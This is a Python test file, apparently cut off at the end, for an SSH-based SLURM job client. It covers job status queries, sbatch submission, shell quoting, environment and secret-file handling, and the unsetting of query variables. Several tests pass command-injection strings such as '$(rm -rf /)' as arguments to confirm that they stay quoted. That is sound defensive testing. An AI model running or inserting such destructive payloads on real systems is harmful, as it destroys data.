"""Tests for srunx.ssh.core.slurm.SlurmRemoteClient.

Uses the facade as a fixture for convenience (it builds the component
graph for us) but exercises the slurm component directly via
``client.slurm.X``. Mocks target the call site:

* ``client.slurm.execute_slurm_command`` for SLURM CLI invocations.
* ``client.connection.execute_command`` for raw shell commands.
* ``client.files.write_remote_file`` / ``validate_remote_script`` for
  file ops the slurm component calls back into.
"""

import re
import shlex
from unittest.mock import Mock, patch

import pytest

from srunx.common.exceptions import (
    SbatchIndeterminateError,
    SbatchRejectedError,
    SbatchSubmitError,
    TransportTimeoutError,
)
from srunx.ssh.core.client import SSHSlurmClient
from srunx.ssh.core.client_types import SlurmJob
from tests.conftest import remote_sbatch_output


@pytest.fixture
def client():
    """Facade with a mocked SSH transport — components share the connection."""
    c = SSHSlurmClient(
        hostname="test.example.com",
        username="testuser",
        key_filename="/test/key",
    )
    c.connection.ssh_client = Mock()
    c.connection.sftp_client = Mock()
    c.connection.proxy_client = None
    return c


_TOKEN_RE = re.compile(r"__SRUNX_SBATCH_BEGIN_([0-9a-f]{32})__")
_remote_shell = remote_sbatch_output


def _answers(out="", err="", rc=0, **noise):
    """``execute_slurm_command`` fake whose sbatch prints *out* / *err*."""
    return Mock(
        side_effect=lambda cmd, *a, **kw: _remote_shell(cmd, out, err, rc, **noise)
    )


class TestHandleSlurmError:
    def test_command_not_found(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "sbatch: command not found", 127)
            assert mock_logger.error.call_count >= 2
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("SLURM commands not found" in msg for msg in error_calls)

    def test_permission_denied(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "Permission denied", 1)
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("Permission denied" in msg for msg in error_calls)

    def test_invalid_partition(self, client):
        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm._handle_slurm_error("sbatch", "Invalid partition specified", 1)
            error_calls = [c[0][0] for c in mock_logger.error.call_args_list]
            assert any("Invalid partition" in msg for msg in error_calls)


class TestGetJobStatus:
    def test_completed(self, client):
        client.slurm.execute_slurm_command = Mock(
            return_value=("12345 COMPLETED", "", 0)
        )
        assert client.slurm.get_job_status("12345") == "COMPLETED"

    def test_not_found(self, client):
        client.slurm.execute_slurm_command = Mock(return_value=("", "Job not found", 1))
        assert client.slurm.get_job_status("99999") == "NOT_FOUND"

    def test_every_query_step_drops_squeue_and_sacct_variables(self, client):
        """#291 review: a login profile's SQUEUE_STATES / SACCT_* would filter
        the rows of every step (sacct, the requeue check, the fallbacks)."""
        from srunx.common.slurm_env import QUERY_ENV_PREFIXES

        calls: list[tuple[str, dict]] = []

        def execute(cmd, *a, **kw):
            calls.append((cmd, kw))
            if cmd.startswith("sacct"):
                return "12345 PREEMPTED", "", 0
            return "srunx-state=PENDING\n\nsrunx-squeue-exit=0 srunx-clusters=\n", "", 0

        client.slurm.execute_slurm_command = execute
        assert client.slurm.get_job_status("12345") == "PENDING"
        assert [c for c, _ in calls][1].startswith("squeue ")
        assert all(
            kw.get("unset_env_prefixes") == QUERY_ENV_PREFIXES for _, kw in calls
        )

    def test_requeue_check_runs_the_discovered_squeue(self, client):
        """The confirmation goes through the one binary lookup of
        ``execute_slurm_command``, after the shared unset loop."""
        client.slurm._slurm_path = "/opt/slurm/bin"
        sent: list[str] = []

        def capture(cmd: str, **_kw):
            sent.append(cmd)
            if "sacct" in cmd:
                return "12345 PREEMPTED\n", "", 0
            return "srunx-state=PENDING\n\nsrunx-squeue-exit=0 srunx-clusters=\n", "", 0

        client.slurm._conn.execute_command = capture
        assert client.slurm.get_job_status("12345") == "PENDING"
        loop = (
            "for v in $(compgen -e); do case $v in SQUEUE_*|SACCT_*) "
            'unset "$v" || { echo "srunx-unset-failed=$v" >&2; exit 1; } ;; '
            "esac; done"
        )
        sacct, squeue = (shlex.split(c)[3] for c in sent)
        assert f"{loop} && /opt/slurm/bin/sacct -j 12345 " in sacct
        assert (
            f"{loop} && /opt/slurm/bin/squeue --local -h -j 12345 -t all "
            "-o 'srunx-state=%T'"
        ) in squeue


class TestMonitorJob:
    def test_completion(self, client):
        job = SlurmJob(job_id="12345", name="test_job")
        client.slurm.get_job_status = Mock(side_effect=["RUNNING", "COMPLETED"])

        with patch("time.sleep"):
            result = client.slurm.monitor_job(job, poll_interval=1)

        assert result.status == "COMPLETED"
        assert client.slurm.get_job_status.call_count == 2

    def test_timeout(self, client):
        job = SlurmJob(job_id="12345", name="test_job")
        client.slurm.get_job_status = Mock(return_value="RUNNING")

        with patch("time.sleep"):
            with patch("time.time", side_effect=[0, 1, 2, 3]):
                result = client.slurm.monitor_job(job, poll_interval=1, timeout=2)

        assert result.status == "TIMEOUT"


class TestSubmitSbatchJob:
    def test_success(self, client):
        script_content = "#!/bin/bash\necho 'Hello World'"
        client.files.write_remote_file = Mock()
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm.execute_slurm_command = _answers("Submitted batch job 12345")

        job = client.slurm.submit_sbatch_job(script_content, job_name="test_job")

        assert job is not None
        assert job.job_id == "12345"
        assert job.name == "test_job"

    def test_failure(self, client):
        script_content = "#!/bin/bash\necho 'Hello World'"
        client.files.write_remote_file = Mock()
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm.execute_slurm_command = _answers(
            err="sbatch: error: invalid option", rc=1
        )

        job = client.slurm.submit_sbatch_job(script_content, job_name="test_job")
        assert job is None


class TestExtraSbatchArgsWiring:
    """extra_sbatch_args must reach both submit paths, quoted, in the
    right position (after --dependency, before the script path)."""

    def _capture(self, client):
        captured: dict[str, str] = {}

        def fake_execute(cmd, **_kw):
            captured["cmd"] = cmd
            return _remote_shell(cmd, "Submitted batch job 12345")

        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.slurm.execute_slurm_command = Mock(side_effect=fake_execute)
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        return captured

    def test_temp_upload_extra_sbatch_args_order(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            dependency="afterok:5",
            extra_sbatch_args=["--time=5:00", "--array=1-10"],
        )

        tokens = shlex.split(captured["cmd"])
        dep_idx = next(i for i, t in enumerate(tokens) if t.startswith("--dependency"))
        script_idx = len(tokens) - 1
        assert tokens[dep_idx + 1] == "--time=5:00"
        assert tokens[dep_idx + 2] == "--array=1-10"
        assert dep_idx + 2 < script_idx

    def test_in_place_extra_sbatch_args_order(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            dependency="afterok:5",
            extra_sbatch_args=["--time=5:00", "--array=1-10"],
        )

        tokens = shlex.split(captured["cmd"])
        dep_idx = next(i for i, t in enumerate(tokens) if t.startswith("--dependency"))
        script_idx = len(tokens) - 1
        assert tokens[dep_idx + 1] == "--time=5:00"
        assert tokens[dep_idx + 2] == "--array=1-10"
        assert dep_idx + 2 < script_idx

    def test_script_args_follow_script_quoted_temp_upload(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            extra_sbatch_args=["--time=5:00"],
            script_args=["cfg.yaml", "--prepare-only", "a b; $(rm -rf /)"],
        )

        # sbatch's own command line inside the markers, up to its ``;``.
        sbatch_line = captured["cmd"].split("sbatch ", 1)[1].split("; srunx_rc")[0]
        tokens = shlex.split(sbatch_line)
        assert tokens[-3:] == ["cfg.yaml", "--prepare-only", "a b; $(rm -rf /)"]
        assert tokens.index("--time=5:00") < len(tokens) - 4

    def test_script_args_follow_script_quoted_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            script_args=["cfg.yaml", "$HOME"],
        )

        assert "/remote/run.sh cfg.yaml '$HOME';" in captured["cmd"]

    def test_extra_sbatch_args_shell_metachars_quoted(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            extra_sbatch_args=["--comment=hello world; $(rm -rf /)"],
        )

        tokens = shlex.split(captured["cmd"])
        assert "--comment=hello world; $(rm -rf /)" in tokens

    def test_extra_sbatch_args_shell_metachars_quoted_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture(client)

        client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            extra_sbatch_args=["--comment=hello world; $(rm -rf /)"],
        )

        tokens = shlex.split(captured["cmd"])
        assert "--comment=hello world; $(rm -rf /)" in tokens

    def test_export_warning_temp_upload(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        self._capture(client)

        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm.submit_sbatch_job(
                "#!/bin/bash\necho hi",
                job_name="test_job",
                job_env_vars={"FOO": "bar"},
                extra_sbatch_args=["--export=NONE"],
            )

        assert mock_logger.warning.called

    def test_export_warning_in_place(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        self._capture(client)

        with patch.object(client.slurm, "logger") as mock_logger:
            client.slurm.submit_remote_sbatch_file(
                "/remote/run.sh",
                job_name="test_job",
                job_env_vars={"FOO": "bar"},
                extra_sbatch_args=["--export=NONE"],
            )

        assert mock_logger.warning.called


class TestJobEnvPropagation:
    """AC-7: job env_vars ride into the remote env prefix + --export=ALL.

    Mocks ``connection.execute_command`` so we can inspect the *full* shell
    command (env prefix + sbatch) that gets sent to the remote — the env
    prefix is assembled in ``execute_slurm_command`` / ``_get_slurm_env_setup``,
    which we exercise for real here.
    """

    def _capture_remote_command(self, client):
        captured: dict[str, str] = {}

        def fake_execute(cmd: str, **_kw):
            captured["cmd"] = cmd
            # execute_slurm_command wraps the real command in
            # ``bash -l -c '<inner>'``; the inner command's own single quotes
            # are re-escaped by that outer wrapper. Unwrap with shlex so
            # assertions see the de-escaped command actually run on the remote.
            try:
                parts = shlex.split(cmd)
                captured["inner"] = parts[-1] if parts else cmd
            except ValueError:
                captured["inner"] = cmd
            if not _TOKEN_RE.search(cmd):
                return ("", "", 0)  # the chmod before an uploaded script
            return _remote_shell(cmd, "Submitted batch job 12345")

        client.connection.execute_command = Mock(side_effect=fake_execute)
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        return captured

    def test_temp_upload_path_env_prefix_and_export_all(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        job = client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            job_env_vars={"FOO": "bar"},
        )

        assert job is not None and job.job_id == "12345"
        assert "export FOO='bar'" in captured["inner"]
        assert "--export=ALL" in captured["inner"]

    def test_in_place_path_env_prefix_and_export_all(self, client):
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        job = client.slurm.submit_remote_sbatch_file(
            "/remote/run.sh",
            job_name="test_job",
            job_env_vars={"FOO": "bar"},
        )

        assert job is not None and job.job_id == "12345"
        assert "export FOO='bar'" in captured["inner"]
        assert "--export=ALL" in captured["inner"]

    def test_env_value_single_quote_escaped(self, client):
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_sbatch_job(
            "#!/bin/bash\necho hi",
            job_name="test_job",
            job_env_vars={"MSG": "it's working"},
        )

        # Single quote escaped as '\'' within the single-quoted value.
        assert "export MSG='it'\\''s working'" in captured["inner"]

    def test_no_job_env_omits_export_all_temp_upload(self, client):
        """No job env → no --export=ALL, so the script's export policy wins."""
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        assert "--export=ALL" not in captured["inner"]

    def test_no_job_env_omits_export_all_in_place(self, client):
        """In-place path must preserve the user's own #SBATCH directives."""
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = self._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert "--export=ALL" not in captured["inner"]


class TestSecretDelivery:
    """REQ-8, REQ-9: profile secret file is sourced + triggers --export=ALL."""

    def _bind_secret_store(self, client, *, exists: bool):
        """Bind a profile secret store and stub its remote-facing methods."""
        client.slurm.bind_profile_name("gpu")
        store = client.slurm._secret_store
        store.exists = Mock(return_value=exists)
        # Account-scoped path: no ``secrets/`` subdir, no profile name.
        store.secret_path = Mock(return_value="/home/tester/.config/srunx/secrets.env")
        return store

    def test_env_setup_sources_secret_file_when_present(self, client):
        self._bind_secret_store(client, exists=True)
        setup = client.slurm._get_slurm_env_setup()
        # Path is shlex.quote'd; a plain path with no metacharacters is emitted
        # verbatim (no surrounding quotes needed). Non-blocking ``if ... fi``
        # form so an unreadable/absent file never fails the actual command.
        assert (
            "if [ -r /home/tester/.config/srunx/secrets.env ]; then "
            "set -a; . /home/tester/.config/srunx/secrets.env; set +a; fi"
        ) in setup

    def test_source_prefix_is_non_blocking_not_and_guarded(self, client):
        """The source prefix must not ``&&``-guard the real slurm command.

        A ``[ -r ] && ...`` chain returns non-zero (and short-circuits the
        joined command line) when the file is unreadable/removed between probe
        and run — blocking squeue/scancel/sbatch. The ``if ...; then ...; fi``
        form always exits 0, so the joined command still runs.
        """
        self._bind_secret_store(client, exists=True)
        setup = client.slurm._get_slurm_env_setup()
        # The secret source segment must be an ``if``-form (always exit 0),
        # never a ``[ -r ... ] &&`` guard.
        assert "if [ -r " in setup
        assert "[ -r /home/tester/.config/srunx/secrets.env ] &&" not in setup

    def test_env_setup_omits_source_when_absent(self, client):
        self._bind_secret_store(client, exists=False)
        setup = client.slurm._get_slurm_env_setup()
        assert "set -a" not in setup

    def test_secret_path_with_special_chars_is_shell_quoted(self, client):
        """A resolved secret path containing a space is single-quoted."""
        store = self._bind_secret_store(client, exists=True)
        store.secret_path = Mock(return_value="/home/my user/.config/srunx/secrets.env")
        setup = client.slurm._get_slurm_env_setup()
        assert ". '/home/my user/.config/srunx/secrets.env'" in setup

    def test_secret_file_probed_once_per_submit_temp_upload(self, client):
        """The --export=ALL decision and the source prefix share one probe."""
        store = self._bind_secret_store(client, exists=True)
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        # Single existence probe drove both the --export=ALL flag and the
        # sourced secret prefix — they are consistent by construction.
        assert store.exists.call_count == 1
        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_file_probed_once_per_submit_in_place(self, client):
        store = self._bind_secret_store(client, exists=True)
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert store.exists.call_count == 1
        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_present_adds_export_all_temp_upload(self, client):
        self._bind_secret_store(client, exists=True)
        client.files.write_remote_file = Mock()
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        # No job env vars, but a secret file exists -> --export=ALL applies.
        client.slurm.submit_sbatch_job("#!/bin/bash\necho hi", job_name="test_job")

        assert "--export=ALL" in captured["inner"]
        assert "secrets.env" in captured["inner"]

    def test_secret_present_adds_export_all_in_place(self, client):
        self._bind_secret_store(client, exists=True)
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        captured = TestJobEnvPropagation()._capture_remote_command(client)

        client.slurm.submit_remote_sbatch_file("/remote/run.sh", job_name="test_job")

        assert "--export=ALL" in captured["inner"]


class TestCleanupJobFiles:
    def test_local_script_with_cleanup(self, client):
        job = SlurmJob(
            job_id="12345",
            name="test_job",
            script_path="/tmp/srunx/test_script.sh",
            is_local_script=True,
            _cleanup=True,
        )
        client.files.cleanup_file = Mock()

        client.slurm.cleanup_job_files(job)

        client.files.cleanup_file.assert_called_once_with("/tmp/srunx/test_script.sh")

    def test_no_cleanup_flag(self, client):
        job = SlurmJob(
            job_id="12345",
            name="test_job",
            script_path="/tmp/srunx/test_script.sh",
            _cleanup=False,
        )
        client.files.cleanup_file = Mock()

        client.slurm.cleanup_job_files(job)
        client.files.cleanup_file.assert_not_called()


class TestUnsetEnvPrefixes:
    """#285: variables of a prefix are unset after the profile and exports."""

    def test_loop_follows_profile_secret_and_exports(self, client):
        setup = client.slurm._get_slurm_env_setup(
            {"SLURM_BITSTR_LEN": "0"}, unset_env_prefixes=("SQUEUE_", "SACCT_")
        )
        loop = setup.index(
            "for v in $(compgen -e); do case $v in SQUEUE_*|SACCT_*) "
            'unset "$v" || { echo "srunx-unset-failed=$v" >&2; exit 1; } ;; '
            "esac; done"
        )
        assert setup.index("source ~/.profile") < loop
        assert setup.index("export SLURM_BITSTR_LEN='0'") < loop

    def test_no_prefixes_no_loop(self, client):
        assert "compgen" not in client.slurm._get_slurm_env_setup()

    @pytest.mark.parametrize("bad", ["squeue_", "SQUEUE", "X;rm", "1A_", ""])
    def test_bad_prefix_is_rejected(self, client, bad):
        with pytest.raises(ValueError, match="prefix"):
            client.slurm._get_slurm_env_setup(unset_env_prefixes=(bad,))

    def test_loop_unsets_only_the_prefixed_variables_in_bash(self, real_subprocess):
        import os
        import shutil
        import subprocess

        from srunx.ssh.core.slurm import unset_env_command

        bash = shutil.which("bash")
        if bash is None:
            pytest.skip("bash not installed")
        env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "SQUEUE_STATES": "PENDING",
            "SACCT_LOCAL": "1",
            "SQUEUEX": "kept",
            "KEEP_ME": "1",
        }
        out = subprocess.run(
            [bash, "-c", unset_env_command(("SQUEUE_", "SACCT_")) + " && env"],
            env=env,
            capture_output=True,
            text=True,
            check=True,
        ).stdout
        names = {line.split("=", 1)[0] for line in out.splitlines() if "=" in line}
        assert "SQUEUE_STATES" not in names
        assert "SACCT_LOCAL" not in names
        assert {"SQUEUEX", "KEEP_ME"} <= names

    def test_read_only_variable_stops_the_command(self, real_subprocess):
        import shutil
        import subprocess

        from srunx.ssh.core.slurm import unset_env_command

        bash = shutil.which("bash")
        if bash is None:
            pytest.skip("bash not installed")
        done = subprocess.run(
            [
                bash,
                "-c",
                "export SQUEUE_STATES=PENDING; readonly SQUEUE_STATES; "
                + unset_env_command(("SQUEUE_",))
                + " && echo ran",
            ],
            capture_output=True,
            text=True,
        )
        assert done.returncode == 1
        assert "ran" not in done.stdout

    def test_read_only_variable_is_named_on_stderr(self, real_subprocess):
        """#291 review: a caller must tell "the query environment could not
        be prepared" from "the command found nothing"."""
        import shutil
        import subprocess

        from srunx.ssh.core.slurm import unset_env_command

        bash = shutil.which("bash")
        if bash is None:
            pytest.skip("bash not installed")
        done = subprocess.run(
            [
                bash,
                "-c",
                "export SACCT_LOCAL=1; readonly SACCT_LOCAL; "
                + unset_env_command(("SQUEUE_", "SACCT_"))
                + " && echo ran",
            ],
            capture_output=True,
            text=True,
        )
        assert done.returncode == 1
        assert "srunx-unset-failed=SACCT_LOCAL" in done.stderr.splitlines()
        assert "ran" not in done.stdout


class TestUnsetChainInBash:
    """The whole remote command in bash: setup, unset loop and command are
    joined with ``&&``, so the command never runs with an inherited
    ``SQUEUE_*`` / ``SACCT_*`` variable still set (#285, #291 review)."""

    def _run(self, client, tmp_path, profile: str, **options):
        import shutil
        import subprocess

        bash = shutil.which("bash")
        if bash is None:
            pytest.skip("bash not installed")
        home = tmp_path / "home"
        home.mkdir(exist_ok=True)
        (home / ".bashrc").write_text(profile)
        slurm_bin = tmp_path / "slurm-bin"
        slurm_bin.mkdir(exist_ok=True)
        squeue = slurm_bin / "squeue"
        squeue.write_text("#!/bin/sh\necho ran\nenv\n")
        squeue.chmod(0o755)
        client.slurm._slurm_path = str(slurm_bin)
        sent: list[str] = []

        def capture(cmd: str, **_kw):
            sent.append(cmd)
            return ("", "", 0)

        client.slurm._conn.execute_command = capture
        client.slurm.execute_slurm_command(
            "squeue --jobs 1", unset_env_prefixes=("SQUEUE_", "SACCT_"), **options
        )
        (cmd,) = sent
        wrapper = shlex.split(cmd)
        assert wrapper[:3] == ["bash", "-l", "-c"]
        # Run the inner command without ``-l``: the chain sources the login
        # files itself, and HOME points at the test's own ``.bashrc``.
        return subprocess.run(
            [bash, "-c", wrapper[3]],
            env={"PATH": "/usr/bin:/bin", "HOME": str(home)},
            capture_output=True,
            text=True,
        )

    def test_profile_variables_do_not_reach_the_command(
        self, client, tmp_path, real_subprocess
    ):
        done = self._run(
            client,
            tmp_path,
            "export SQUEUE_STATES=PENDING\nexport SACCT_LOCAL=1\nexport KEEP_ME=1\n",
        )
        assert done.returncode == 0, done.stderr
        lines = done.stdout.splitlines()
        assert "ran" in lines
        names = {line.split("=", 1)[0] for line in lines if "=" in line}
        assert not {"SQUEUE_STATES", "SACCT_LOCAL"} & names
        assert "KEEP_ME" in names

    def test_read_only_profile_variable_stops_the_command(
        self, client, tmp_path, real_subprocess
    ):
        done = self._run(
            client,
            tmp_path,
            "export SQUEUE_STATES=PENDING\nreadonly SQUEUE_STATES\n",
        )
        assert done.returncode == 1
        assert "ran" not in done.stdout.splitlines()

    def test_read_only_profile_variable_stops_before_the_answer_marker(
        self, client, tmp_path, real_subprocess
    ):
        """#291 + #297: the unset loop's ``exit 1`` comes before the marker, so
        ``queue_by_ids`` reads the call as "no answer", never as squeue's."""
        from srunx.ssh.core.slurm import UNSET_FAILED_MARKER

        marker = "0123456789abcdef"
        done = self._run(
            client,
            tmp_path,
            "export SQUEUE_STATES=PENDING\nreadonly SQUEUE_STATES\n",
            begin_marker=marker,
        )
        assert done.returncode == 1
        assert marker not in done.stdout.split("\n")
        assert "ran" not in done.stdout.splitlines()
        assert f"{UNSET_FAILED_MARKER}=SQUEUE_STATES" in done.stderr.splitlines()

    @pytest.mark.parametrize("banner", ["Welcome to dgx", "Welcome to dgx\\n"])
    def test_marker_line_separates_login_output_from_the_command(
        self, client, tmp_path, real_subprocess, banner
    ):
        """#297: login output without a final newline cannot glue onto the
        command's first line; the marker starts a line of its own."""
        marker = "0123456789abcdef"
        done = self._run(
            client,
            tmp_path,
            f"printf '{banner}'\nexport SQUEUE_STATES=PENDING\n",
            begin_marker=marker,
        )
        assert done.returncode == 0, done.stderr
        lines = done.stdout.split("\n")
        assert lines[0] == "Welcome to dgx"
        after = lines[lines.index(marker) + 1 :]
        assert after[0] == "ran"
        assert not [line for line in after if line.startswith("SQUEUE_STATES=")]

    def test_loop_and_command_are_joined_with_and(self, client):
        sent: list[str] = []

        def capture(cmd: str, **_kw):
            sent.append(cmd)
            return ("", "", 0)

        client.slurm._slurm_path = "/opt/slurm/bin"
        client.slurm._conn.execute_command = capture
        client.slurm.execute_slurm_command(
            "squeue --jobs 1",
            job_env_vars={"SLURM_BITSTR_LEN": "0"},
            unset_env_prefixes=("SQUEUE_",),
        )
        inner = shlex.split(sent[0])[3]
        loop = (
            "for v in $(compgen -e); do case $v in SQUEUE_*) "
            'unset "$v" || { echo "srunx-unset-failed=$v" >&2; exit 1; } ;; '
            "esac; done"
        )
        assert (
            f"export SLURM_BITSTR_LEN='0' && {loop} && /opt/slurm/bin/squeue --jobs 1"
        ) in inner

    def test_marker_follows_the_loop_and_precedes_the_rewritten_command(self, client):
        sent: list[str] = []

        def capture(cmd: str, **_kw):
            sent.append(cmd)
            return ("", "", 0)

        client.slurm._slurm_path = "/opt/slurm/bin"
        client.slurm._conn.execute_command = capture
        client.slurm.execute_slurm_command(
            "squeue --jobs 1",
            unset_env_prefixes=("SQUEUE_",),
            begin_marker="0123456789abcdef",
        )
        inner = shlex.split(sent[0])[3]
        assert inner.endswith(
            "esac; done && printf '\\n%s\\n' 0123456789abcdef && "
            "/opt/slurm/bin/squeue --jobs 1"
        )
        assert re.search(r"!\S", sent[0]) is None

    @pytest.mark.parametrize("bad", ["", "a b", "x;rm", "ab'c"])
    def test_marker_must_be_letters_and_digits(self, client, bad):
        with pytest.raises(ValueError, match="marker"):
            client.slurm.execute_slurm_command("squeue", begin_marker=bad)


class TestJobStatusInBash:
    """``get_job_status`` end to end: the real command lines run in bash
    against fake ``sacct`` / ``squeue`` binaries and a login profile (#291)."""

    @pytest.fixture
    def cluster(self, client, tmp_path, real_subprocess):
        import shutil
        import subprocess

        bash = shutil.which("bash")
        if bash is None:
            pytest.skip("bash not installed")
        home = tmp_path / "home"
        home.mkdir()
        slurm_bin = tmp_path / "slurm-bin"
        slurm_bin.mkdir()
        client.slurm._slurm_path = str(slurm_bin)

        def run_in_bash(cmd: str, **_kw):
            wrapper = shlex.split(cmd)
            assert wrapper[:3] == ["bash", "-l", "-c"]
            done = subprocess.run(
                [bash, "-c", wrapper[3]],
                env={"PATH": "/usr/bin:/bin", "HOME": str(home)},
                capture_output=True,
                text=True,
            )
            return done.stdout, done.stderr, done.returncode

        client.slurm._conn.execute_command = run_in_bash

        def setup(*, profile="", sacct="123          PREEMPTED", rows=(), err="", rc=0):
            (home / ".bashrc").write_text(profile)
            self._script(slurm_bin / "sacct", f"echo '{sacct}'")
            squeue_err = f"echo '{err}' >&2" if err else ""
            self._script(
                slurm_bin / "squeue",
                "fmt=\n"
                'while [ $# -gt 0 ]; do [ "$1" = "-o" ] && fmt=$2; shift; done\n'
                f"for s in {' '.join(rows)}; do "
                'printf \'%s\\n\' "$fmt" | sed "s/%T/$s/"; done\n'
                f"{squeue_err}\nexit {rc}",
            )
            return client.slurm

        return setup

    @staticmethod
    def _script(path, body: str) -> None:
        path.write_text(f"#!/bin/sh\n{body}\n")
        path.chmod(0o755)

    def test_requeued_job_keeps_polling(self, cluster):
        slurm = cluster(rows=("RUNNING",))

        assert slurm.get_job_status("123") == "RUNNING"

    def test_job_gone_from_the_controller_has_ended(self, cluster):
        slurm = cluster(err="slurm_load_jobs error: Invalid job id specified", rc=1)

        assert slurm.get_job_status("123") == "PREEMPTED"

    def test_array_task_gone_from_the_controller_has_ended(self, cluster):
        """squeue prints no row and exits 0 for a purged task of an array
        whose siblings remain (it loads the array by its parent id)."""
        slurm = cluster(sacct="123_4        PREEMPTED")

        assert slurm.get_job_status("123_4") == "PREEMPTED"

    def test_plain_id_with_no_row_keeps_polling(self, cluster):
        """A partial (federation) answer: no row, exit 0, for a plain id."""
        slurm = cluster()

        assert slurm.get_job_status("123") == "ERROR"

    def test_squeue_without_local_keeps_polling(self, cluster):
        """Slurm before 17.11 rejects ``--local`` (getopt, exit 1). A login
        file printing ``Invalid job id`` on stderr does not make it an end."""
        from pathlib import Path

        slurm = cluster(
            profile="echo 'slurm_load_jobs error: Invalid job id specified' >&2\n"
        )
        self._script(
            Path(slurm._slurm_path) / "squeue",
            'for a in "$@"; do [ "$a" = --local ] && {\n'
            "  echo \"squeue: unrecognized option '--local'\" >&2\n"
            "  echo 'Try \"squeue --help\" for more information' >&2\n"
            "  exit 1\n"
            "}; done\n"
            "printf 'srunx-state=PREEMPTED\\n'",
        )

        assert slurm.get_job_status("123") == "ERROR"

    def test_squeue_variables_of_the_profile_are_removed(self, cluster):
        """A profile's SQUEUE_STATES would hide the job's rows (this fake
        squeue prints none while it is set)."""
        from pathlib import Path

        slurm = cluster(profile="export SQUEUE_STATES=PENDING\n")
        self._script(
            Path(slurm._slurm_path) / "squeue",
            "[ -n \"$SQUEUE_STATES\" ] && exit 0\nprintf 'srunx-state=RUNNING\\n'",
        )

        assert slurm.get_job_status("123") == "RUNNING"

    @pytest.mark.parametrize("clusters", ["a,b", "all"])
    def test_several_clusters_cannot_confirm(self, cluster, clusters):
        """Requeued and running on one cluster, unknown on the other: squeue
        prints the row and exits 1 with ``Invalid job id``."""
        slurm = cluster(
            profile=f"export SLURM_CLUSTERS={clusters}\n",
            rows=("RUNNING",),
            err="slurm_load_jobs error: Invalid job id specified",
            rc=1,
        )

        assert slurm.get_job_status("123") == "ERROR"

    def test_one_cluster_in_slurm_clusters_is_fine(self, cluster):
        slurm = cluster(profile="export SLURM_CLUSTERS=gpu\n", rows=("PENDING",))

        assert slurm.get_job_status("123") == "PENDING"

    def test_read_only_query_variable_is_not_job_not_found(self, cluster):
        """Reviewer: before, every step failed and the job was NOT_FOUND."""
        from srunx.common.exceptions import QueryEnvironmentError

        slurm = cluster(
            profile="export SQUEUE_STATES=PENDING\nreadonly SQUEUE_STATES\n",
            rows=("RUNNING",),
        )

        with pytest.raises(QueryEnvironmentError) as info:
            slurm.get_job_status("123")
        assert info.value.variable == "SQUEUE_STATES"
        assert "SQUEUE_STATES" in str(info.value)


class TestEnvVarSecurity:
    """Env-var key validation (#222) and debug-log redaction (#221)."""

    def test_redact_exports_masks_values(self):
        from srunx.ssh.core.slurm import _redact_exports

